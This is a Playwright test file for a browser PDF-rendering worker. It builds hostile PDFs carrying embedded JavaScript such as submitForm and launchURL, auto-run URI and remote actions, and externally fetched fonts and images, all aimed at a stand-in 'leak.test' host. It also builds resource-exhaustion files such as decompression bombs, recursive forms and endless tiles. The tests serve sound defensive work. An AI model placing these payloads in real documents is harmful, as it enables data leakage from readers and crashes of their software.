// PDFs as a hostile author would make them, in the worker that draws them, with the headers of the web server.
import { deflateSync } from "node:zlib";
import { expect, test } from "@playwright/test";
import { line, pdfOf } from "../../src/nsh/chat/documents/pdf-fixture.ts";
import { startListeners } from "./listeners.mjs";

let net;
test.beforeAll(async () => { net = await startListeners(); });
test.afterAll(() => net.close());

/** Opens a PDF as `pdf-pages-web.ts` does, and draws its pages. Ends after `limit` whatever the file does, and says how long the page around it was ever held up. */
async function draw(page, file, { pages = [1], width = 400, limit = 20_000 } = {}) {
  if (page.url() === "about:blank") await page.goto("/");
  return page.evaluate(async ({ file, pages, width, limit }) => {
    const at = (name) => new URL(`/assets/${name}`, location.href).href;
    const bytes = Uint8Array.from(atob(file), (letter) => letter.charCodeAt(0));
    let held = 0, last = performance.now();
    const beat = setInterval(() => { const now = performance.now(); held = Math.max(held, now - last); last = now; }, 20);
    const worker = new Worker(at("pdf/pdf-thread.js"), { type: "module" });
    const drawn = {};
    let of, trouble;
    const ended = new Promise((resolve) => {
      worker.onerror = () => resolve("broken");
      setTimeout(() => resolve("too slow"), limit);
      worker.onmessage = async ({ data }) => {
        if ("trouble" in data) { trouble = data.trouble; return resolve("refused"); }
        if (data.sizes) { of = data.of; for (const page of pages) worker.postMessage({ page, width }); return; }
        if (data.picture) {
          const picture = await createImageBitmap(new Blob([data.picture]));
          const canvas = new OffscreenCanvas(picture.width, picture.height), context = canvas.getContext("2d");
          context.drawImage(picture, 0, 0);
          const pixels = context.getImageData(0, 0, picture.width, picture.height).data;
          const [x, y] = [picture.width >> 1, picture.height >> 1];
          let dark = 0;
          for (let index = 0; index < pixels.length; index += 4) if (pixels[index] < 128) dark++;
          drawn[data.page] = { width: picture.width, height: picture.height, dark, middle: [...pixels.slice(4 * (y * picture.width + x), 4 * (y * picture.width + x) + 3)], text: data.text, more: data.more, missing: data.missing };
        } else drawn[data.page] = "not drawn";
        if (Object.keys(drawn).length === pages.length) resolve("drawn");
      };
    });
    worker.postMessage({ file: bytes, most: 200, addresses: { pdf: at("pdf/pdf.js"), worker: at("pdf/pdf.worker.js"), maps: at("pdf/cmaps.json"), parts: at("pdf/parts.json") } }, [bytes.buffer]);
    const end = await ended;
    clearInterval(beat);
    worker.terminate();
    return { end, of, trouble, drawn, held: Math.round(held) };
  }, { file: Buffer.from(file).toString("base64"), pages, width, limit });
}

const words = (text, size = 20) => line(60, 420, size, text);

test("pages are drawn with their text, also with fonts that the file does not have", async ({ page }) => {
  const { drawn, of } = await draw(page, pdfOf({ pages: [words("One page", 60), `1 0 0 rg 0 0 595 842 re f ${words("Another")}`] }), { pages: [2, 1] });
  expect(of).toBe(2);
  expect(drawn[1]).toMatchObject({ width: 400, height: 566, text: "One page" });
  expect(drawn[1].dark).toBeGreaterThan(500);
  expect(drawn[2].middle).toEqual([255, 0, 0]);
  // As ReportLab writes Chinese: by the codes of a font that every reader is to have.
  const chinese = pdfOf({
    pages: ["BT /C1 60 Tf 60 420 Td <4F60597D4E16754C> Tj ET"], resources: "/Font<</C1 100 0 R>>", fonts: [],
    objects: {
      100: "<</Type/Font/Subtype/Type0/BaseFont/STSong-Light/Encoding/UniGB-UCS2-H/DescendantFonts[101 0 R]>>",
      101: "<</Type/Font/Subtype/CIDFontType0/BaseFont/STSong-Light/CIDSystemInfo<</Registry(Adobe)/Ordering(GB1)/Supplement 0>>/DW 1000/FontDescriptor 102 0 R>>",
      102: "<</Type/FontDescriptor/FontName/STSong-Light/Flags 6/FontBBox[-25 -254 1000 880]/Ascent 880/Descent -120/CapHeight 880/ItalicAngle 0/StemV 93>>",
    },
  });
  const shown = (await draw(page, chinese)).drawn[1];
  expect(shown.text).toBe("你好世界");
  expect(shown.dark).toBeGreaterThan(1000);
});

test("a page without all of its pictures says so", async ({ page }) => {
  // A black picture too large to draw would have covered the word.
  const black = ["<</Type/XObject/Subtype/Image/Width 8000/Height 8001/BitsPerComponent 1/ColorSpace/DeviceGray/Filter/FlateDecode>>", deflateSync(Buffer.alloc(8_001_000))];
  const broken = ["<</Type/XObject/Subtype/Image/Width 20/Height 20/BitsPerComponent 8/ColorSpace/DeviceRGB/Filter/DCTDecode>>", Buffer.from("no picture")];
  const small = ["<</Type/XObject/Subtype/Image/Width 2/Height 2/BitsPerComponent 8/ColorSpace/DeviceGray>>", Buffer.alloc(4)];
  const file = (picture) => pdfOf({ pages: [`${words("approved", 40)} q 595 0 0 842 0 0 cm /X1 Do Q`, words("Only words")], resources: "/XObject<</X1 100 0 R>>", objects: { 100: picture } });
  for (const picture of [black, broken]) {
    const { drawn } = await draw(page, file(picture), { pages: [1, 2, 1] });
    expect([drawn[1].missing, drawn[2].missing]).toEqual([true, false]);
  }
  const { drawn } = await draw(page, file(small));
  expect([drawn[1].missing, drawn[1].middle]).toEqual([false, [0, 0, 0]]);
  // Of a long text a screen reader gets the beginning, and hears that there is more.
  const long = await draw(page, pdfOf({ pages: [Array.from({ length: 80 }, (_, row) => line(20, 830 - row * 10, 8, "word ".repeat(20))).join(""), words("short")] }), { pages: [1, 2] });
  expect([long.drawn[1].text.length, long.drawn[1].more, long.drawn[2].more]).toEqual([4000, true, false]);
});

test("nothing in a PDF runs, leaves it or is fetched", async ({ page }, { project }) => {
  const word = `pdf-${project.name}`;
  const to = (way) => `http://${way}.${word}.leak.test:${net.web}/`;
  const messages = [];
  await page.exposeFunction("told", (data) => messages.push(data));
  await page.goto("/");
  await page.evaluate(() => { addEventListener("message", ({ data }) => told(data)); window.alert = () => told("alert"); });
  const script = `app.alert(1);this.submitForm("${to("submit")}");app.launchURL("${to("launch")}");this.getURL("${to("geturl")}")`;
  const hostile = pdfOf({
    pages: [`${words("It is here", 50)} /X1 Do`],
    catalog: `/OpenAction<</S/JavaScript/JS(${script.replace(/[()]/g, "\\$&")})>>/AA<</WC<</S/URI/URI(${to("close")})>>>>/Names<</JavaScript<</Names[(a) 103 0 R]>>/EmbeddedFiles<</Names[(x.html) 104 0 R]>>>>/AcroForm<</Fields[105 0 R]/NeedAppearances true/XFA 106 0 R>>`,
    page: `/AA<</O<</S/GoToR/F<</FS/URL/F(${to("remote")})>>/D[0/Fit]>>>>/Annots[107 0 R 105 0 R 108 0 R 109 0 R]`,
    resources: "/XObject<</X1 110 0 R>>/Font<</E1 111 0 R>>",
    objects: {
      103: `<</S/JavaScript/JS(${script.replace(/[()]/g, "\\$&")})>>`,
      104: `<</Type/Filespec/FS/URL/F(${to("filespec")})>>`,
      105: `<</Type/Annot/Subtype/Widget/FT/Tx/T(f)/V(v)/DA(/E1 12 Tf 0 g)/Rect[50 50 200 80]/AA<</K 103 0 R/F 103 0 R/C 103 0 R>>>>`,
      106: ["<<>>", Buffer.from(`<xdp:xdp xmlns:xdp="http://ns.adobe.com/xdp/"><template xmlns="http://www.xfa.org/schema/xfa-template/3.3/"><subform><draw><value><image href="${to("xfa")}"/></value></draw></subform></template></xdp:xdp>`)],
      107: `<</Type/Annot/Subtype/Link/Rect[0 0 595 842]/A<</S/URI/URI(${to("link")})>>>>`,
      108: `<</Type/Annot/Subtype/RichMedia/Rect[0 0 99 99]/RichMediaContent<</Assets<</Names[(a) 104 0 R]>>>>>>`,
      109: `<</Type/Annot/Subtype/Movie/Rect[0 0 99 99]/Movie<</F 104 0 R/Poster true>>>>`,
      // A picture and a font whose data are said to be elsewhere.
      110: [`<</Type/XObject/Subtype/Image/Width 8/Height 8/BitsPerComponent 8/ColorSpace/DeviceGray/F<</FS/URL/F(${to("image")})>>>>`, new Uint8Array(64)],
      111: `<</Type/Font/Subtype/TrueType/BaseFont/url\\(${to("font").replaceAll("/", "#2F")}\\)/FontDescriptor<</Type/FontDescriptor/FontName/Arial,url#28${to("fontname").replaceAll("/", "#2F")}#29/Flags 32/FontFile2<</F<</FS/URL/F(${to("fontfile")})>>>>>>>>`,
    },
  });
  const { end, drawn } = await draw(page, hostile);
  expect(end).toBe("drawn");
  expect(drawn[1].text).toContain("It is here");
  expect(drawn[1].dark).toBeGreaterThan(300);
  await page.waitForTimeout(1500);
  expect(net.reached(word)).toEqual([]);
  expect(messages).toEqual([]);
  expect(page.url()).toBe("http://localhost:8130/");
});

/** A picture of zeros that is small when packed. */
const zeros = (width, height, packed) => [`<</Type/XObject/Subtype/Image/Width ${width}/Height ${height}/BitsPerComponent 8/ColorSpace/DeviceRGB/Filter/FlateDecode>>`, packed];

test.describe("a file made to hang the chat", () => {
  const nested = (depth) => Object.fromEntries(Array.from({ length: depth }, (_, index) =>
    [100 + index, [`<</Type/XObject/Subtype/Form/BBox[0 0 595 842]/Resources<</XObject<</N ${100 + index + 1} 0 R>>>>>>`, Buffer.from(index === depth - 1 ? "0 0 9 9 re f" : "/N Do ".repeat(10))]]));
  const files = {
    "a picture of 100,000 pixels each way": () => pdfOf({ pages: ["595 0 0 842 0 0 cm /X1 Do"], resources: "/XObject<</X1 100 0 R>>", objects: { 100: zeros(100_000, 100_000, deflateSync(Buffer.alloc(30_000_000))) } }),
    "forms in forms, ten billion in all": () => pdfOf({ pages: ["/N Do"], resources: "/XObject<</N 100 0 R>>", objects: nested(11) }),
    "a form that holds itself": () => pdfOf({ pages: ["/N Do"], resources: "/XObject<</N 100 0 R>>", objects: { 100: ["<</Type/XObject/Subtype/Form/BBox[0 0 9 9]/Resources<</XObject<</N 100 0 R>>>>>>", Buffer.from("/N Do")] } }),
    "a page of kilometres": () => pdfOf({ pages: [words("x")], size: [14_400_000, 14_400_000] }),
    "a page as thin as a hair": () => pdfOf({ pages: [words("x")], size: [100_000, 0.01] }),
    "a pattern of endless tiles": () => pdfOf({ pages: ["/Pattern cs /P1 scn 0 0 595 842 re f"], resources: "/Pattern<</P1 100 0 R>>", objects: { 100: ["<</Type/Pattern/PatternType 1/PaintType 1/TilingType 1/BBox[0 0 1 1]/XStep 0.0001/YStep 0.0001/Resources<<>>>>", Buffer.from("0 0 1 1 re f")] } }),
    "a million pages that are one": () => Buffer.from(Buffer.from(pdfOf({ pages: [words("x")] })).toString("latin1").replace("/Count 1/", "/Count 1000000/"), "latin1"),
  };
  for (const [name, make] of Object.entries(files)) {
    test(name, async ({ page }) => {
      const { end, held, drawn } = await draw(page, make(), { limit: 6000 });
      // It is drawn, refused or stopped, and the page around it goes on.
      expect(["drawn", "refused", "too slow"]).toContain(end);
      if (drawn[1]?.width) expect(drawn[1].width * drawn[1].height).toBeLessThanOrEqual(8_100_000);
      expect(held).toBeLessThan(1500);
      // The next file is drawn as if nothing had been.
      expect((await draw(page, pdfOf({ pages: [words("Fine")] }))).drawn[1].text).toBe("Fine");
    });
  }
});

test("a file that is none is refused", async ({ page }) => {
  expect(await draw(page, Buffer.from("%PDF-1.7\nnothing"))).toMatchObject({ end: "refused", trouble: "damaged" });
});
